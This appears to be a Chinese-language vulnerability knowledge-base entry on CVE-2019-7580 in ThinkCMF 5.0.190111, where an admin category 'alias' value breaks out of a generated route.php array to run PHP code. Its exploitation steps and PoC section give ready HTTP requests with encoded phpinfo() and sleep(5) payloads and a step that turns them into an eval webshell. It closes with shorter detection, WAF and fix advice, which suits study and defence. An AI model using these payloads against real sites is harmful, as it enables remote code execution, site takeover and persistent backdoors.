---
id: web-php-framework-thinkcmf-admin-category-alias-route-php-injection-rce
title: ThinkCMF 5.0.190111 后台分类别名 alias 单引号未过滤：闭合 route.php 数组注入 PHP 代码，include data/conf/route.php 触发 RCE（CVE-2019-7580）
type: scenario
domain: web
path: web/php/framework
technique: thinkcmf5-admin-category-alias-route-php-injection-rce
tags:
- php
- thinkcmf
- thinkphp5
- framework
- rce
- route-injection
- file-write
- cve-2019-7580
- admin
cve:
- CVE-2019-7580
severity: high
confidence: high
affected_versions: ThinkCMF 5.0.190111
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T14:56:11+08:00'
  notes: 已对照原文全文与img01-14核对：addpost.html 的 alias 单引号闭合 route.php 数组注入、include app/route.php → include data/conf/route.php 触发 phpinfo()/sleep(5)、var_export+stripslashes+file_put_contents 写 route.php 的流程与截图一致。修正：原理段 setRoute 两处调用按 img06 原文代码改为 setRoute($data[alias], portal/List/index, [id=>$sid], 2, 5000) 与 setRoute($data[alias]./:id, portal/Article/index, [cid=>$sid], 2, 4999)（同步改 staging 草稿）。CVE-2019-7580 与原文一致，原文所引CVE描述明确写 ThinkCMF 5.0.190111，affected_versions 保留。原文另提 CVE-2019-6713 为关联记录未写入细节；无来源/URL残留。
url: /docs/web/php/framework/web-php-framework-thinkcmf-admin-category-alias-route-php-injection-rce/
draft: false
kb_aliases:
- CVE-2019-7580
- ThinkCMF 5.0.190111 后台 RCE
- ThinkCMF admin_category alias 注入
- route.php 数组注入
- ThinkCMF 5 route.php 代码执行
- data/conf/route.php 注入
---

## 一句话结论

ThinkCMF 5.0.190111 后台「添加分类」接口 `portal/admin_category/addpost.html` 把 `alias` 参数原样当路由的 `url` 存库，随后 `RouteModel::getRoutes()` 用 `var_export` 拼路由数组并 `file_put_contents` 写入 `data/conf/route.php`；`alias` 里的单引号没被过滤，可闭合数组键字符串注入任意 PHP 表达式（如 `1'=>array(""),phpinfo(),'2`），下次请求 `App::routeCheck` 经 `app/route.php` `include` 该文件即执行，后台权限变代码执行（CVE-2019-7580）。

## 原理

- **入口到写库**：`AdminCategoryController::addPost()`：`$data = $this->request->param()` → `$this->validate($data,'PortalCategory')` → `$portalCategoryModel->addCategory($data)`。
- **alias 被当路由 url 入库**：`PortalCategoryModel::addCategory()` 末尾 `$routeModel = new RouteModel();` 在 `$data['alias']` 与 `$id` 非空时调 `$routeModel->setRoute($data['alias'], 'portal/List/index', ['id'=>$sid], 2, 5000)` 与 `$routeModel->setRoute($data['alias'].'/:id', 'portal/Article/index', ['cid'=>$sid], 2, 4999)`，再 `$routeModel->getRoutes(true)`。`setRoute()` 中 `$fullUrl = $this->buildFullUrl($action,$vars)`（如 `portal/List/index?id=1`），查无 `full_url` 时 `insert(['full_url'=>$fullUrl,'url'=>$url,'list_order'=>...,'type'=>...])`——`alias` 即 `url` 字段。
- **写 route.php**：`getRoutes()` 查 `status=1` 路由按 `list_order` 升序生成 `$allRoutes`，建 `data/conf` 目录后 `file_put_contents($route_file, "<?php\treturn ".stripslashes(var_export($allRoutes,true)).";")`，`$route_file = data/conf/route.php`。
- **单引号闭合注入**：`var_export` 把每个路由键输出成单引号字符串（`'<alias>/:id' => array(...)`），而 `alias` 未过滤单引号：`alias = a'=>array("test_by_cqq"),phpinfo(),'b` 时生成 `'a'=>array("test_by_cqq"),phpinfo(),'b/:id' => array(...)`——`phpinfo()` 成了数组字面量里的一个元素表达式。
- **触发**：`App::routeCheck()` 在 `$dispatch` 为空时做 URL 路由检测，先 `include app/route.php`，其中 `if (file_exists(CMF_ROOT."data/conf/route.php")) $runtimeRoutes = include CMF_ROOT."data/conf/route.php";`——include 即执行数组里的 `phpinfo()`（带登录 cookie 访问 `/portal/admin_category/index.html` 即可）。
- **前提**：需后台登录态（`POST .../addpost.html`）；该漏洞是在复现更早的 CVE-2019-6713（同文件 `data/conf/route.php` 的另一种注入）时发现。

## 触发条件

- ThinkCMF 5.0.190111（含 `portal/admin_category/addpost.html` 与 `data/conf/route.php` 路由缓存机制）；
- 攻击者已登录后台（有管理员会话 Cookie）；
- `alias` 参数未做单引号等字符过滤（校验规则不过滤 `'`）；
- 站点 `data/conf` 可写（不存在会 `mkdir`）、`data/conf/route.php` 可写；
- 之后有一次请求会走到 `routeCheck` → include `data/conf/route.php`。

## 利用步骤

1. 登录后台，向 `POST /portal/admin_category/addpost.html` 发 `parent_id=0&name=111&alias=<payload>`（URL 编码）。
2. 验证：`alias=a%27%3D%3Earray(%22%22)%2Csleep(5)%2C%27b`（解码 `a'=>array(""),sleep(5),'b`），提交后访问 `/portal/admin_category/index.html` 观察是否延迟约 5 秒。
3. 换 `phpinfo()`：`alias=1'%3D%3Earray(%22%22)%2Cphpinfo()%2C'2`（解码 `1'=>array(""),phpinfo(),'2`），写入后 `cat data/conf/route.php` 可见 `'1'=>array(""),phpinfo(),'2/:id' => ...`。
4. 带登录 cookie 访问 `/portal/admin_category/index.html`，`include data/conf/route.php` 执行 `phpinfo()`。
5. 把 `phpinfo()` 换成写 webshell 的表达式（如 `file_put_contents('/var/www/html/s.php','<?php eval($_POST[1]);')`）重复步骤 3–4，即可落马。

## PoC

```http
POST /portal/admin_category/addpost.html HTTP/1.1
Host: 192.168.170.209
Content-Length: 183
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Cookie: PHPSESSID=<后台会话>; admin_username=admin
Connection: close

parent_id=0&name=111&alias=1'%3D%3Earray(%22%22)%2Cphpinfo()%2C'2
```

写入后的 `data/conf/route.php`（节选，`var_export` + stripslashes 生成）：

```php
<?php	return array (
 '1'=>array(""),phpinfo(),'2/:id' => array (
   0 => 'portal/Article/index?cid=1',
   1 => array (),
   2 => array ( 'id' => '\d+', 'cid' => '\d+', ),
 ),
);
```

```http
GET /portal/admin_category/index.html HTTP/1.1
Host: 192.168.170.209
Cookie: PHPSESSID=<后台会话>; admin_username=admin
```

（`include data/conf/route.php` 时 `phpinfo()` 作为数组元素表达式被执行。）

sleep 版（免 phpinfo 被裁）：

```
alias=a%27%3D%3Earray(%22%22)%2Csleep(5)%2C%27b
```

## 变体与关联

- 变体：注入表达式可用任意无参/带参 PHP 函数（`phpinfo()`、`sleep(5)`、`file_put_contents(...)`、`system(...)`）；`alias` 也可配合 `$data['alias'].'/'.$id` 那一处 `setRoute` 注入；[CVE-2019-6713] 是同一 `data/conf/route.php` 文件写入的另一种入口（`portal/List/index`、`list/:id` 向量）。
- 关联：[[web-php-framework-thinkcmf-fetch-content-rce]]（ThinkCMF 前台 fetch 模板内容注入 RCE，旧版）、[[web-php-framework-thinkcmf-sp-set-dynamic-config-authocode-s-cache-newline-php-rce]]（ThinkCMF/ThinkPHP 3.2.3 缓存写 PHP）、[[web-php-framework-thinkphp-build-module-name-code-injection-controller-include]]（ThinkPHP 5 模块名代码注入写 controller 并 include）。
- 边界：未登录后台、`alias` 被追加过滤/校验、`data/conf` 不可写、或 `data/conf/route.php` 不被 include（路由缓存机制关闭）时链断。

## 检测与防御

- 修复：升级 ThinkCMF 到修复版本；对 `alias` 做严格白名单/正则（只允许 `[a-zA-Z0-9_-]`，过滤 `'`、`\`、`,`、`(`、`)` 等）；写 route.php 时用 `var_export` 之外的转义方式（对 key 做 `addslashes`）或不在可执行 PHP 中拼用户输入。
- 路由缓存文件放不可写目录或加签名/哈希校验；`data/conf/route.php` 应只由程序生成并校验内容。
- 检测：`admin_category/addpost.html` 请求的 `alias` 含 `'`/`=>`/`array(`/`(` 等字符；`data/conf/route.php` 出现非数组字面量表达式；带登录态访问 `/portal/admin_category/index.html` 后出现函数调用（如 phpinfo）等异常。
- WAF：拦截 `alias` 中的 URL 编码单引号 `%27` 与 `phpinfo`/`sleep` 等函数名组合。
